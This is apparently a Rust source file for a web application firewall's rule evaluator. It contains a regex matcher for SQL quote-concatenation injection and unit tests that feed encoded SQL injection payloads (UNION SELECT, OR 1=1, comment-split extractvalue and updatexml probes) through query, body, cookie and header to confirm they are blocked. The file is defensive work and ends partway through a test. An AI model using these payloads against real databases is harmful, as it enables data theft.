use std::sync::LazyLock;

use regex::Regex;

use crate::config::{Action, CompiledConfig, CompiledRule, Phase, ResponseSpec};
use crate::protection::RuleLimitCheck;
use crate::request_view::{RequestView, ResponseView};
use crate::rules::matcher::{
    Matcher, PayloadMatcher, TARGET_BODY, TARGET_COOKIES, TARGET_HEADERS, TARGET_PATH, TARGET_QUERY,
};

/// Built-in SQL quote-breakout `||` concatenation and SQLite `==` expression
/// injection matcher (`sql-injection/quote-concat-expression`).
///
/// Catches keyword-free LIKE/expression injections such as `'||'%'||'`,
/// `'||(1+1)||'`, `'||(1==1)||'`, `'||char(37)||'`, `' || true || '`, and
/// `'||(1+1)--` across path, query, body, cookies, and headers while avoiding
/// false positives on benign boolean/text expressions like `a || b`,
/// `'foo' || 'bar'`, and `O'Reilly || Smith`.
static SQL_CONCAT_MATCHER: LazyLock<Matcher> = LazyLock::new(|| {
    let regexes = [
        // 1. Single-quoted symmetric `||` sandwich: `' || <expr> || '`
        r"(?i)'\s*\|\|\s*(?:'[^;&'\r\n]{0,48}'|\([^;&\r\n]{1,120}\)|[a-z_][a-z0-9_]{0,24}\([^;&\r\n]{0,80}\)|true\b|false\b|null\b|[+-]?\d+(?:\.\d+)?(?:\s*[+\-*/%]\s*[+-]?\d+(?:\.\d+)?)*)\s*\|\|\s*'",
        // 2. Double-quoted symmetric `||` sandwich: `" || <expr> || "`
        r#"(?i)"\s*\|\|\s*(?:"[^;&"\r\n]{0,48}"|\([^;&\r\n]{1,120}\)|[a-z_][a-z0-9_]{0,24}\([^;&\r\n]{0,80}\)|true\b|false\b|null\b|[+-]?\d+(?:\.\d+)?(?:\s*[+\-*/%]\s*[+-]?\d+(?:\.\d+)?)*)\s*\|\|\s*""#,
        // 3. SQLite `==` literal comparison after `||` or quote-`&&`
        r#"(?i)(?:\|\||['"]\s*&&)(?:\s|\+|\()*['"\(]*(?:0x[0-9a-f]+|0b[01]+|[+-]?\d+(?:\.\d+)?|'[a-z0-9_%]{0,24}'|"[a-z0-9_%]{0,24}")['"\)]*\s*==\s*['"\(]*(?:0x[0-9a-f]+|0b[01]+|[+-]?\d+(?:\.\d+)?|'[a-z0-9_%]{0,24}'|"[a-z0-9_%]{0,24}")['"\)]*"#,
        // 4. Quote-breakout `||` expression terminated by a SQL comment (`--`, `#`, `/*`)
        r#"(?i)['"]\s*\|\|\s*(?:['"][^;&'"\r\n]{0,48}['"]|\([^;&\r\n]{1,120}\)|[a-z_][a-z0-9_]{0,24}\([^;&\r\n]{0,80}\)|true\b|false\b)\s*(?:--|#|/\*)"#,
    ]
    .into_iter()
    .map(|pattern| Regex::new(pattern).expect("built-in sql_concat regex is valid"))
    .collect();

    Matcher {
        payload: Some(PayloadMatcher {
            regexes,
            targets: TARGET_PATH | TARGET_QUERY | TARGET_BODY | TARGET_COOKIES | TARGET_HEADERS,
        }),
        ..Matcher::default()
    }
});

#[derive(Debug)]
pub struct MatchRecord {
    pub category: String,
    pub rule: String,
    pub action: Action,
    pub phase: Phase,
    /// The match was past the rule's own per-source budget.
    pub rate_limited: bool,
}

#[derive(Debug)]
pub struct Blocked {
    pub category: String,
    pub rule: String,
    pub response: ResponseSpec,
    pub phase: Phase,
    pub rate_limited: bool,
}

#[derive(Debug, Default)]
pub struct EvalOutcome {
    pub blocked: Option<Blocked>,
    /// The ALLOW rule that stopped evaluation, if any. Callers need this to
    /// distinguish "no rule matched" from "a rule explicitly trusted the
    /// request" when a body could not be inspected completely.
    pub allowed: Option<MatchRecord>,
    pub logs: Vec<MatchRecord>,
    /// BLOCK matches recorded without enforcement in the global detection
    /// mode. Traffic is forwarded, but every entry is audited.
    pub detections: Vec<MatchRecord>,
}

/// How a phase is evaluated. The WebSocket variants only apply the payload
/// target of their phase to the inspected message.
#[derive(Clone, Copy)]
enum Mode {
    Request,
    WebsocketRequest,
    Response,
    WebsocketResponse,
}

fn matches(
    mode: Mode,
    rule: &CompiledRule,
    view: &RequestView<'_>,
    response: Option<&ResponseView<'_>>,
) -> bool {
    match mode {
        Mode::Request => rule.matcher.matches(view),
        Mode::WebsocketRequest => rule.matcher.matches_websocket(view),
        Mode::Response => match response {
            Some(response) => rule.matcher.matches_response(view, response),
            None => rule.matcher.matches(view),
        },
        Mode::WebsocketResponse => {
            response.is_some_and(|response| rule.matcher.matches_websocket_response(view, response))
        }
    }
}

pub fn evaluate(
    config: &CompiledConfig,
    view: &RequestView<'_>,
    limits: Option<&dyn RuleLimitCheck>,
) -> EvalOutcome {
    evaluate_phase(config, Phase::Request, view, None, limits, Mode::Request)
}

/// Evaluate a post-upgrade WebSocket message. Request conditions still scope
/// the rules, but only the body target is matched against the message payload.
pub fn evaluate_websocket(
    config: &CompiledConfig,
    view: &RequestView<'_>,
    limits: Option<&dyn RuleLimitCheck>,
) -> EvalOutcome {
    evaluate_phase(
        config,
        Phase::Request,
        view,
        None,
        limits,
        Mode::WebsocketRequest,
    )
}

pub fn evaluate_response(
    config: &CompiledConfig,
    view: &RequestView<'_>,
    response: &ResponseView<'_>,
) -> EvalOutcome {
    evaluate_phase(
        config,
        Phase::Response,
        view,
        Some(response),
        None,
        Mode::Response,
    )
}

/// Evaluate a server-to-client WebSocket message. Response conditions scope the
/// handshake response and the tunnel's request, and only rules that match
/// `response_body` are applied to the message payload.
pub fn evaluate_websocket_response(
    config: &CompiledConfig,
    view: &RequestView<'_>,
    response: &ResponseView<'_>,
) -> EvalOutcome {
    evaluate_phase(
        config,
        Phase::Response,
        view,
        Some(response),
        None,
        Mode::WebsocketResponse,
    )
}

fn evaluate_phase(
    config: &CompiledConfig,
    phase: Phase,
    view: &RequestView<'_>,
    response: Option<&ResponseView<'_>>,
    limits: Option<&dyn RuleLimitCheck>,
    mode: Mode,
) -> EvalOutcome {
    let mut outcome = EvalOutcome::default();
    let detection = config.mode().is_detection();

    for category in config
        .categories
        .iter()
        .filter(|category| category.phase == phase)
    {
        if let Some(threshold) = category.threshold {
            let mut score = 0u32;
            let mut last: Option<&CompiledRule> = None;
            for rule in &category.rules {
                let matched = matches(mode, rule, view, response);
                if matched {
                    score += 1;
                    last = Some(rule);
                }
            }

            let Some(last) = last.filter(|_| score >= threshold) else {
                continue;
            };

            match category.action {
                Some(Action::Block) if detection => {
                    outcome.detections.push(MatchRecord {
                        category: category.name.clone(),
                        rule: last.name.clone(),
                        action: Action::Block,
                        phase,
                        rate_limited: false,
                    });
                }
                Some(Action::Block) => {
                    outcome.blocked = Some(Blocked {
                        category: category.name.clone(),
                        rule: last.name.clone(),
                        response: category.response.clone().unwrap_or_default(),
                        phase,
                        rate_limited: false,
                    });
                    return outcome;
                }
                Some(Action::Log) => outcome.logs.push(MatchRecord {
                    category: category.name.clone(),
                    rule: last.name.clone(),
                    action: Action::Log,
                    phase,
                    rate_limited: false,
                }),
                _ => {}
            }
            continue;
        }

        for rule in &category.rules {
            let matched = matches(mode, rule, view, response);
            if !matched {
                continue;
            }

            let mut rate_limited = false;
            if let Some(limit) = &rule.limit {
                let within = limits.is_some_and(|check| {
                    check.permit(&rule.limit_key, view.source_ip, limit, &config.protection)
                });
                if within {
                    continue;
                }
                rate_limited = true;
            }

            let Some(action) = rule.action.or(category.action) else {
                continue;
            };

            match action {
                Action::Allow => {
                    outcome.allowed = Some(MatchRecord {
                        category: category.name.clone(),
                        rule: rule.name.clone(),
                        action,
                        phase,
                        rate_limited: false,
                    });
                    return outcome;
                }
                Action::Block if detection => {
                    outcome.detections.push(MatchRecord {
                        category: category.name.clone(),
                        rule: rule.name.clone(),
                        action,
                        phase,
                        rate_limited,
                    });
                }
                Action::Block => {
                    let response = rule
                        .response
                        .clone()
                        .or_else(|| category.response.clone())
                        .unwrap_or_default();
                    outcome.blocked = Some(Blocked {
                        category: category.name.clone(),
                        rule: rule.name.clone(),
                        response,
                        phase,
                        rate_limited,
                    });
                    return outcome;
                }
                Action::Log => outcome.logs.push(MatchRecord {
                    category: category.name.clone(),
                    rule: rule.name.clone(),
                    action,
                    phase,
                    rate_limited: false,
                }),
            }
        }
    }

    if phase == Phase::Request && config.limits.hardening.sql_concat {
        let hit = match mode {
            Mode::Request => SQL_CONCAT_MATCHER.matches(view),
            Mode::WebsocketRequest => SQL_CONCAT_MATCHER.matches_websocket(view),
            Mode::Response | Mode::WebsocketResponse => false,
        };
        if hit {
            if detection {
                outcome.detections.push(MatchRecord {
                    category: "sql-injection".to_owned(),
                    rule: "quote-concat-expression".to_owned(),
                    action: Action::Block,
                    phase,
                    rate_limited: false,
                });
            } else {
                outcome.blocked = Some(Blocked {
                    category: "sql-injection".to_owned(),
                    rule: "quote-concat-expression".to_owned(),
                    response: ResponseSpec::default(),
                    phase,
                    rate_limited: false,
                });
            }
        }
    }

    outcome
}

#[cfg(test)]
mod tests {
    use http::{HeaderMap, Method, StatusCode, Uri};

    use super::*;
    use crate::config;
    use crate::request_view::{RequestView, ResponseView};

    fn evaluate_request(yaml: &str, path_and_query: &str) -> EvalOutcome {
        let config = config::parse(yaml).expect("valid test config");
        let method = Method::GET;
        let uri: Uri = path_and_query.parse().expect("valid URI");
        let headers = HeaderMap::new();
        let view = RequestView::new(
            &method,
            &uri,
            &headers,
            b"",
            "127.0.0.1".parse().expect("valid IP"),
        );
        evaluate(&config, &view, None)
    }

    const BASE: &str = "listen: 127.0.0.1:8080\nupstream: http://127.0.0.1:3000\n";

    #[test]
    fn no_match_is_pass_through() {
        let yaml = format!("{BASE}categories: []\n");
        let outcome = evaluate_request(&yaml, "/hello");
        assert!(outcome.blocked.is_none());
        assert!(outcome.logs.is_empty());
    }

    #[test]
    fn allow_query_marker_cannot_shadow_blocks_when_appended() {
        let yaml = format!(
            "{BASE}categories:
  - name: trusted-marker
    action: ALLOW
    rules:
      - name: marker
        match: {{ regex: '^q=tokenfree$', in: [query] }}
  - name: protected
    action: BLOCK
    rules:
      - name: no-secret
        match: {{ path: ^/secret }}
"
        );

        // The marker request itself is still trusted.
        assert!(
            evaluate_request(&yaml, "/secret?q=tokenfree")
                .blocked
                .is_none()
        );

        // Appending the marker to any other request keeps the BLOCK active.
        for appended in ["/secret?q=tokenfree&z=1", "/secret?a=zz&q=tokenfree"] {
            let outcome = evaluate_request(&yaml, appended);
            assert!(outcome.blocked.is_some(), "{appended} must be blocked");
        }
    }

    #[test]
    fn allow_prefix_cannot_shadow_a_path_decoded_one_stage_less() {
        let yaml = format!(
            "{BASE}categories:
  - name: allow-static
    action: ALLOW
    rules:
      - name: allowed-prefix
        match: {{ path: '^/allowed' }}
  - name: protect
    action: BLOCK
    rules:
      - name: secret
        match: {{ path: '^/secret' }}
"
        );
        let outcome = evaluate_request(&yaml, "/allowed/a%252fb/../../secret");
        assert_eq!(outcome.blocked.expect("blocked").rule, "secret");
    }

    #[test]
    fn category_action_applies_to_rules() {
        let yaml = format!(
            "{BASE}categories:
  - name: sqli
    action: BLOCK
    rules:
      - name: union
        match: {{ path: / }} 
"
        );
        let outcome = evaluate_request(&yaml, "/?q=x");
        assert!(outcome.blocked.is_some());
    }

    #[test]
    fn rule_action_overrides_category() {
        let yaml = format!(
            "{BASE}categories:
  - name: scanners
    action: LOG
    rules:
      - name: sensitive
        action: BLOCK
        match: {{ path: /admin }}
"
        );
        let outcome = evaluate_request(&yaml, "/admin");
        assert!(outcome.blocked.is_some());
        assert!(outcome.logs.is_empty());
    }

    #[test]
    fn allow_short_circuits_later_categories() {
        let yaml = format!(
            "{BASE}categories:
  - name: trusted
    action: ALLOW
    rules:
      - name: local
        match: {{ source_ip: 127.0.0.1 }}
  - name: catch-all
    action: BLOCK
    rules:
      - name: everything
        match: {{ path: ^/ }}
"
        );
        let outcome = evaluate_request(&yaml, "/anything");
        assert!(outcome.blocked.is_none());
        assert!(outcome.allowed.is_some());
    }

    #[test]
    fn log_continues_to_later_block() {
        let yaml = format!(
            "{BASE}categories:
  - name: logging
    action: LOG
    rules:
      - name: every-request
        match: {{ path: ^/ }}
  - name: catch-all
    action: BLOCK
    rules:
      - name: everything
        match: {{ path: ^/ }}
"
        );
        let outcome = evaluate_request(&yaml, "/anything");
        assert_eq!(outcome.logs.len(), 1);
        assert!(outcome.blocked.is_some());
    }

    #[test]
    fn detection_mode_records_blocks_and_keeps_evaluating() {
        let yaml = format!(
            "{BASE}mode: detection
categories:
  - name: catch-all
    action: BLOCK
    rules:
      - name: everything
        match: {{ path: ^/ }}
  - name: logging
    action: LOG
    rules:
      - name: every-request
        match: {{ path: ^/ }}
"
        );
        let outcome = evaluate_request(&yaml, "/anything");
        assert!(outcome.blocked.is_none());
        assert_eq!(outcome.detections.len(), 1);
        assert_eq!(outcome.detections[0].rule, "everything");
        assert_eq!(outcome.detections[0].action, Action::Block);
        assert_eq!(outcome.logs.len(), 1);
    }

    #[test]
    fn detection_mode_keeps_allow_short_circuit() {
        let yaml = format!(
            "{BASE}mode: detection
categories:
  - name: catch-all
    action: BLOCK
    rules:
      - name: everything
        match: {{ path: ^/ }}
  - name: trusted
    action: ALLOW
    rules:
      - name: local
        match: {{ path: ^/ }}
"
        );
        let outcome = evaluate_request(&yaml, "/anything");
        assert!(outcome.blocked.is_none());
        assert_eq!(outcome.detections.len(), 1);
        assert_eq!(outcome.allowed.expect("allow short-circuits").rule, "local");
    }

    #[test]
    fn detection_mode_records_threshold_category() {
        let yaml = format!(
            "{BASE}mode: detection
categories:
  - name: anomaly
    action: BLOCK
    threshold: 2
    rules:
      - name: weak-one
        match: {{ path: ^/x$ }}
      - name: weak-two
        match: {{ regex: beta }}
"
        );
        let outcome = evaluate_request(&yaml, "/x?q=beta");
        assert!(outcome.blocked.is_none());
        assert_eq!(outcome.detections.len(), 1);
        assert_eq!(outcome.detections[0].category, "anomaly");
        assert_eq!(outcome.detections[0].rule, "weak-two");
    }

    #[tokio::test(start_paused = true)]
    async fn rule_limit_is_transparent_until_exceeded() {
        use crate::protection::ProtectionState;

        let yaml = format!(
            "{BASE}categories:
  - name: brute-force
    action: BLOCK
    rules:
      - name: many-logins
        limit: {{ requests: 1, window: 60s }}
        match: {{ path: ^/login }}
"
        );
        let config = config::parse(&yaml).expect("valid test config");
        let state = ProtectionState::new();
        let method = Method::POST;
        let uri: Uri = "/login".parse().expect("valid URI");
        let headers = HeaderMap::new();
        let view = RequestView::new(
            &method,
            &uri,
            &headers,
            b"",
            "127.0.0.1".parse().expect("valid IP"),
        );

        let outcome = evaluate(&config, &view, Some(&state));
        assert!(outcome.blocked.is_none());

        let outcome = evaluate(&config, &view, Some(&state));
        let blocked = outcome.blocked.expect("blocked");
        assert!(blocked.rate_limited);
    }

    #[tokio::test(start_paused = true)]
    async fn detection_mode_rule_limit_records_instead_of_blocking() {
        use crate::protection::ProtectionState;

        let yaml = format!(
            "{BASE}mode: detection
categories:
  - name: brute-force
    action: BLOCK
    rules:
      - name: many-logins
        limit: {{ requests: 1, window: 60s }}
        match: {{ path: ^/login }}
"
        );
        let config = config::parse(&yaml).expect("valid test config");
        let state = ProtectionState::new();
        let method = Method::POST;
        let uri: Uri = "/login".parse().expect("valid URI");
        let headers = HeaderMap::new();
        let view = RequestView::new(
            &method,
            &uri,
            &headers,
            b"",
            "127.0.0.1".parse().expect("valid IP"),
        );

        let outcome = evaluate(&config, &view, Some(&state));
        assert!(outcome.detections.is_empty());

        let outcome = evaluate(&config, &view, Some(&state));
        assert!(outcome.blocked.is_none());
        assert_eq!(outcome.detections.len(), 1);
        assert!(outcome.detections[0].rate_limited);
    }

    #[test]
    fn threshold_category_blocks_only_after_enough_matches() {
        let yaml = format!(
            "{BASE}categories:
  - name: anomaly
    action: BLOCK
    threshold: 2
    rules:
      - name: weak-one
        match: {{ path: ^/x$ }}
      - name: weak-two
        match: {{ regex: beta }}
"
        );
        let outcome = evaluate_request(&yaml, "/x");
        assert!(outcome.blocked.is_none());

        let outcome = evaluate_request(&yaml, "/x?q=beta");
        let blocked = outcome.blocked.expect("blocked");
        assert_eq!(blocked.category, "anomaly");
        assert_eq!(blocked.rule, "weak-two");
        assert!(!blocked.rate_limited);
    }

    #[test]
    fn threshold_log_category_records_once_when_reached() {
        let yaml = format!(
            "{BASE}categories:
  - name: noisy-anomaly
    action: LOG
    threshold: 2
    rules:
      - name: weak-one
        match: {{ path: ^/x$ }}
      - name: weak-two
        match: {{ regex: beta }}
"
        );
        let outcome = evaluate_request(&yaml, "/x");
        assert!(outcome.logs.is_empty());

        let outcome = evaluate_request(&yaml, "/x?q=beta");
        assert_eq!(outcome.logs.len(), 1);
        assert_eq!(outcome.logs[0].rule, "weak-two");
        assert!(outcome.blocked.is_none());
    }

    #[test]
    fn default_block_response_is_403() {
        let yaml = format!(
            "{BASE}categories:
  - name: catch-all
    action: BLOCK
    rules:
      - name: everything
        match: {{ path: ^/ }}
"
        );
        let outcome = evaluate_request(&yaml, "/");
        let blocked = outcome.blocked.expect("blocked");
        assert_eq!(blocked.response.status, 403);
    }

    fn evaluate_response_for(yaml: &str, status: StatusCode, body: &[u8]) -> EvalOutcome {
        let config = config::parse(yaml).expect("valid test config");
        let method = Method::GET;
        let uri: Uri = "/test".parse().expect("valid URI");
        let headers = HeaderMap::new();
        let view = RequestView::new(
            &method,
            &uri,
            &headers,
            b"",
            "127.0.0.1".parse().expect("valid IP"),
        );
        let response = ResponseView::new(status, &headers, body, false);
        evaluate_response(&config, &view, &response)
    }

    fn evaluate_bundled_response(config: &CompiledConfig, path: &str, body: &[u8]) -> EvalOutcome {
        evaluate_bundled_response_with_status(config, StatusCode::OK, path, body)
    }

    fn evaluate_bundled_response_with_status(
        config: &CompiledConfig,
        status: StatusCode,
        path: &str,
        body: &[u8],
    ) -> EvalOutcome {
        let method = Method::GET;
        let uri: Uri = path.parse().expect("valid URI");
        let request_headers = HeaderMap::new();
        let view = RequestView::new(
            &method,
            &uri,
            &request_headers,
            b"",
            "127.0.0.1".parse().expect("valid IP"),
        );
        let mut response_headers = HeaderMap::new();
        response_headers.insert(
            "content-type",
            "text/html; charset=UTF-8"
                .parse()
                .expect("valid content type"),
        );
        let response = ResponseView::new(status, &response_headers, body, false);
        evaluate_response(config, &view, &response)
    }

    fn evaluate_websocket_response_for(
        yaml: &str,
        headers: &HeaderMap,
        body: &[u8],
    ) -> EvalOutcome {
        let config = config::parse(yaml).expect("valid test config");
        let method = Method::GET;
        let uri: Uri = "/ws".parse().expect("valid URI");
        let view = RequestView::new(
            &method,
            &uri,
            headers,
            b"",
            "127.0.0.1".parse().expect("valid IP"),
        );
        let response = ResponseView::new(StatusCode::SWITCHING_PROTOCOLS, headers, body, false);
        evaluate_websocket_response(&config, &view, &response)
    }

    #[test]
    fn request_phase_skips_response_categories() {
        let yaml = format!(
            "{BASE}categories:
  - name: response-leak
    phase: response
    action: BLOCK
    rules:
      - name: leak
        match: {{ regex: secret }}
"
        );
        let outcome = evaluate_request(&yaml, "/");
        assert!(outcome.blocked.is_none());
        assert!(outcome.logs.is_empty());
    }

    #[test]
    fn response_phase_blocks_and_ignores_request_categories() {
        let yaml = format!(
            "{BASE}categories:
  - name: catch-all
    action: BLOCK
    rules:
      - name: everything
        match: {{ path: ^/ }}
  - name: response-leak
    phase: response
    action: BLOCK
    rules:
      - name: leak
        match: {{ regex: secret }}
"
        );
        let outcome = evaluate_response_for(&yaml, StatusCode::OK, b"the secret is out");
        let blocked = outcome.blocked.expect("blocked");
        assert_eq!(blocked.phase, config::Phase::Response);
        assert_eq!(blocked.rule, "leak");

        let outcome = evaluate_response_for(&yaml, StatusCode::OK, b"nothing to see");
        assert!(outcome.blocked.is_none());
    }

    #[test]
    fn detection_mode_response_records_without_replacing_it() {
        let yaml = format!(
            "{BASE}mode: detection
categories:
  - name: response-leak
    phase: response
    action: BLOCK
    rules:
      - name: leak
        match: {{ regex: secret }}
"
        );
        let outcome = evaluate_response_for(&yaml, StatusCode::OK, b"the secret is out");
        assert!(outcome.blocked.is_none());
        assert_eq!(outcome.detections.len(), 1);
        assert_eq!(outcome.detections[0].phase, config::Phase::Response);
        assert_eq!(outcome.detections[0].rule, "leak");
    }

    #[test]
    fn response_log_continues_to_later_block() {
        let yaml = format!(
            "{BASE}categories:
  - name: noisy
    phase: response
    action: LOG
    rules:
      - name: every-response
        match: {{ status: 5xx }}
  - name: errors
    phase: response
    action: BLOCK
    rules:
      - name: server-error
        match: {{ status: 5xx }}
"
        );
        let outcome = evaluate_response_for(&yaml, StatusCode::SERVICE_UNAVAILABLE, b"oops");
        assert_eq!(outcome.logs.len(), 1);
        assert_eq!(outcome.logs[0].phase, config::Phase::Response);
        assert!(outcome.blocked.is_some());
    }

    #[test]
    fn response_allow_short_circuits_later_response_categories() {
        let yaml = format!(
            "{BASE}categories:
  - name: trusted-responses
    phase: response
    action: ALLOW
    rules:
      - name: ok
        match: {{ status: 200 }}
  - name: catch-all
    phase: response
    action: BLOCK
    rules:
      - name: everything
        match: {{ status: 2xx }}
"
        );
        let outcome = evaluate_response_for(&yaml, StatusCode::OK, b"fine");
        assert!(outcome.blocked.is_none());
        assert!(outcome.allowed.is_some());

        let outcome = evaluate_response_for(&yaml, StatusCode::CREATED, b"fine");
        assert!(outcome.blocked.is_some());
        assert!(outcome.allowed.is_none());
    }

    #[test]
    fn request_allow_does_not_stop_response_rules() {
        let yaml = format!(
            "{BASE}categories:
  - name: trusted
    action: ALLOW
    rules:
      - name: local
        match: {{ source_ip: 127.0.0.1 }}
  - name: response-leak
    phase: response
    action: BLOCK
    rules:
      - name: leak
        match: {{ regex: secret }}
"
        );
        let outcome = evaluate_request(&yaml, "/");
        assert!(outcome.blocked.is_none());
        assert!(outcome.allowed.is_some());

        let outcome = evaluate_response_for(&yaml, StatusCode::OK, b"secret");
        assert!(outcome.blocked.is_some());
        assert!(outcome.allowed.is_none());
    }

    #[test]
    fn websocket_response_blocks_a_matching_server_message() {
        let yaml = format!(
            "{BASE}categories:
  - name: response-leaks
    phase: response
    action: LOG
    rules:
      - name: private-key
        action: BLOCK
        match: {{ regex: 'BEGIN [A-Z ]*PRIVATE KEY', in: [response_body] }}
"
        );
        let headers = HeaderMap::new();
        let outcome =
            evaluate_websocket_response_for(&yaml, &headers, b"-----BEGIN RSA PRIVATE KEY-----");
        let blocked = outcome.blocked.expect("blocked");
        assert_eq!(blocked.phase, config::Phase::Response);
        assert_eq!(blocked.rule, "private-key");

        let outcome = evaluate_websocket_response_for(&yaml, &headers, b"hello from the origin");
        assert!(outcome.blocked.is_none());
    }

    #[test]
    fn websocket_response_skips_rules_without_a_body_condition() {
        let yaml = format!(
            "{BASE}categories:
  - name: hardening
    phase: response
    action: BLOCK
    rules:
      - name: frame-options-deny
        match: {{ response_headers: {{ X-Frame-Options: '^DENY$' }} }}
"
        );
        let mut headers = HeaderMap::new();
        headers.insert("x-frame-options", "DENY".parse().expect("header value"));

        let config = config::parse(&yaml).expect("valid config");
        let method = Method::GET;
        let uri: Uri = "/ws".parse().expect("valid URI");
        let view = RequestView::new(
            &method,
            &uri,
            &headers,
            b"",
            "127.0.0.1".parse().expect("valid IP"),
        );

        let response = ResponseView::new(StatusCode::OK, &headers, b"", false);
        assert!(
            evaluate_response(&config, &view, &response)
                .blocked
                .is_some()
        );

        let response = ResponseView::new(StatusCode::SWITCHING_PROTOCOLS, &headers, b"", false);
        assert!(
            evaluate_websocket_response(&config, &view, &response)
                .blocked
                .is_none()
        );
    }

    #[test]
    fn websocket_response_status_scopes_to_the_handshake() {
        let yaml = format!(
            "{BASE}categories:
  - name: ok-only
    phase: response
    action: BLOCK
    rules:
      - name: ok-body
        match: {{ status: 200, regex: secret }}
  - name: upgrade-only
    phase: response
    action: BLOCK
    rules:
      - name: upgrade-body
        match: {{ status: 101, regex: secret }}
"
        );
        let headers = HeaderMap::new();
        let outcome = evaluate_websocket_response_for(&yaml, &headers, b"secret");
        let blocked = outcome.blocked.expect("the 101 rule matches");
        assert_eq!(blocked.rule, "upgrade-body");
    }

    #[test]
    fn bundled_default_page_rules_block_vendor_pages() {
        let config = config::parse(include_str!("../../rules.example.yaml"))
            .expect("example configuration must parse");
        let cases = [
            (
                "/",
                "<html><head><title>Apache2 Ubuntu Default Page: It works</title></head>\
                 <body><h1>It works!</h1></body></html>",
            ),
            (
                "/index.html",
                "<html><head><title>It works!</title></head>\
                 <body><h1>It works!</h1></body></html>",
            ),
            (
                "/index.nginx-debian.html",
                "<html><head><title>Welcome to nginx!</title></head>\
                 <body><h1>Welcome to nginx!</h1><p>If you see this page, the nginx web \
                 server is successfully installed and working.</p></body></html>",
            ),
            (
                "/iisstart.htm",
                "<html><head><title>IIS Windows Server</title></head>\
                 <body><h1>Internet Information Services</h1></body></html>",
            ),
        ];
        for (path, body) in cases {
            let outcome = evaluate_bundled_response(&config, path, body.as_bytes());
            let blocked = outcome
                .blocked
                .unwrap_or_else(|| panic!("{path} must be blocked"));
            assert_eq!(blocked.category, "default-pages", "{path}");
        }

        let outcome = evaluate_bundled_response_with_status(
            &config,
            StatusCode::FORBIDDEN,
            "/",
            b"<html><head><title>Red Hat Enterprise Linux Test Page</title></head></html>",
        );
        let blocked = outcome
            .blocked
            .expect("the RHEL 403 default page must be blocked");
        assert_eq!(blocked.category, "default-pages");
    }

    #[test]
    fn bundled_default_page_rules_keep_application_pages() {
        let config = config::parse(include_str!("../../rules.example.yaml"))
            .expect("example configuration must parse");
        let cases = [
            (
                "/",
                "<html><head><title>Acme</title></head>\
                 <body>Welcome to Acme</body></html>",
            ),
            (
                "/index.html",
                "<html><head><title>Acme</title></head></html>",
            ),
            (
                "/iisstart.htm",
                "<html><head><title>Acme</title></head></html>",
            ),
            (
                "/not-a-default-document.html",
                "<html><head><title>It works!</title></head></html>",
            ),
        ];
        for (path, body) in cases {
            let outcome = evaluate_bundled_response(&config, path, body.as_bytes());
            assert!(outcome.blocked.is_none(), "{path} must pass");
        }
    }

    fn evaluate_bundled_request(
        method: Method,
        uri: &str,
        headers: &HeaderMap,
        body: &[u8],
    ) -> EvalOutcome {
        let config = config::parse(include_str!("../../rules.example.yaml"))
            .expect("example configuration must parse");
        evaluate_bundled_request_with_config(&config, method, uri, headers, body)
    }

    fn evaluate_bundled_request_with_config(
        config: &CompiledConfig,
        method: Method,
        uri: &str,
        headers: &HeaderMap,
        body: &[u8],
    ) -> EvalOutcome {
        let uri: Uri = uri.parse().expect("valid URI");
        let source = "198.51.100.9".parse().expect("valid IP");
        let view = RequestView::with_body_decoding(&method, &uri, headers, body, source, true);
        evaluate(config, &view, None)
    }

    fn bundled_rule(uri: &str) -> Option<String> {
        evaluate_bundled_request(Method::GET, uri, &HeaderMap::new(), b"")
            .blocked
            .map(|blocked| blocked.rule)
    }

    #[test]
    fn bundled_rules_cover_commented_and_parenthesized_sqli() {
        for uri in [
            "/p?id=1%20UNION(%20SELECT%201",
            "/p?id=1%20OR/**/1=1",
            "/p?id=1%20OR(1)=1",
        ] {
            assert!(bundled_rule(uri).is_some(), "{uri} must be blocked");
        }
    }

    #[test]
    fn bundled_rules_cover_comment_split_sql_functions() {
        for uri in [
            "/vulnerabilities/sqli/?id=1&id=x%27+AND+concat%280x7e%2cextractvalue%2f%2a%2a%2f%281%2cconcat%280x7e%2c%28%2f%2a%2a%2fSELECT+secret+FROM+lab_canary+LIMIT+1%29%29%29%29+--+-&Submit=Submit",
            "/vulnerabilities/sqli/?id=x%27+AND+extractvalue%2f%2a%2a%2f%281%2cquery%29--+-",
            "/vulnerabilities/sqli/?id=1%27+AND+updatexml%2f%2a%2a%2f%281%2c1%2c1%29--+-",
            "/vulnerabilities/sqli/?id=1%27+AND+floor%2f%2a%2a%2f%28rand%2f%2a%2a%2f%280%29%29--+-",
            "/vulnerabilities/sqli/?id=1%27+AND+%28%2f%2a%2a%2fSELECT+user%28%29%29--+-",
            "/vulnerabilities/sqli/?id=1%27+AND+database%2f%2a%2a%2f%28%29%3D0x64767761--+-",
            "/vulnerabilities/sqli/?id=1%27+OR+if%2f%2a%2a%2f%281%3D1%2c1%2c0%29--+-",
        ] {
            assert!(bundled_rule(uri).is_some(), "{uri} must be blocked");
        }

        let mut headers = HeaderMap::new();
        headers.insert(
            "content-type",
            "application/x-www-form-urlencoded"
                .parse()
                .expect("header value"),
        );
        let outcome = evaluate_bundled_request(
            Method::POST,
            "/vulnerabilities/sqli/",
            &headers,
            b"id=x%27+AND+extractvalue%2f%2a%2a%2f%281%2cquery%29--+-",
        );
        assert!(outcome.blocked.is_some(), "comment-split form body");

        let mut headers = HeaderMap::new();
        headers.insert(
            "cookie",
            "id=x%27%20AND%20extractvalue%2f%2a%2a%2f%281%2cquery%29--+-"
                .parse()
                .expect("header value"),
        );
        let outcome =
            evaluate_bundled_request(Method::GET, "/vulnerabilities/sqli/?id=1", &headers, b"");
        assert!(outcome.blocked.is_some(), "comment-split cookie");

        let mut headers = HeaderMap::new();
        headers.insert(
            "x-forwarded-for",
            "x%27%20AND%20extractvalue%2f%2a%2a%2f%281%2cquery%29--+-"
                .parse()
                .expect("header value"),
        );
        let outcome =
            evaluate_bundled_request(Method::GET, "/vulnerabilities/sqli/?id=1", &headers, b"");
        assert!(outcome.blocked.is_some(), "comment-split header");
    }

    #[test]
    fn bundled_rules_keep_sql_comment_prose_allowed() {
        for uri in [
            "/docs/sql?q=extractvalue+function+and+comment+syntax",
            "/docs/sql?q=floor+rand+explanation",
            "/docs/sql?q=what+does+%2F%2A%2A%2F+separate+in+SQL",
            "/docs/sql?q=SELECT+inside+parentheses+in+SQL+joins",
        ] {
            assert!(bundled_rule(uri).is_none(), "{uri} must pass");
        }
    }

    #[test]
    fn bundled_rules_cover_extended_shell_file_utilities() {
        let config = config::parse(include_str!("../../rules.example.yaml"))
            .expect("example configuration must parse");
        let mut headers = HeaderMap::new();
        headers.insert(
            "content-type",
            "application/x-www-form-urlencoded"
